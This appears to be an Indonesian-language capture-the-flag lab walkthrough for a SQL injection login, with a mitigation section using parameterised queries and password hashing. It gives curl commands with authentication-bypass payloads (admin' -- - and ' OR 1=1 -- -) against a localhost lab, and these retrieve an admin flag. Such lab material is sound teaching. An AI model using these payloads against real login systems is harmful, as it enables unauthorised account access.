# Walkthrough — SQL Injection Login

1. Start lab, mis. `BASE=http://127.0.0.1:41235`.

2. Kirim kredensial normal:

   ```bash
   curl -s -X POST "$BASE/api/login" -H 'Content-Type: application/json' \
     -d '{"username":"peserta","password":"peserta123"}'
   ```

3. Query server kira-kira:

   ```sql
   SELECT id, username, role, note FROM users
   WHERE username = '<username>' AND password = '<password>'
   ```

4. Kirim payload komentar SQL pada username:

   ```bash
   curl -s -X POST "$BASE/api/login" -H 'Content-Type: application/json' \
     -d '{"username":"admin'"'"' -- -","password":"x"}'
   ```

   Query menjadi:

   ```sql
   SELECT id, username, role, note FROM users
   WHERE username = 'admin' -- -' AND password = 'x'
   ```

   Baris admin ditemukan tanpa memeriksa password. Respons memuat `role: admin` dan `note`
   berisi flag `LKS{...}`.

   Alternatif payload: username `' OR 1=1 -- -` akan mengembalikan baris pertama (admin).

5. Submit flag.

# Mitigasi

```python
row = conn.execute(
    "SELECT id, username, role, note FROM users WHERE username = ? AND password = ?",
    (username, password),
).fetchone()
```

Simpan password dalam bentuk hash (Argon2id/bcrypt) dan bandingkan dengan `verify`.
Nonaktifkan pesan error SQL yang verbose.
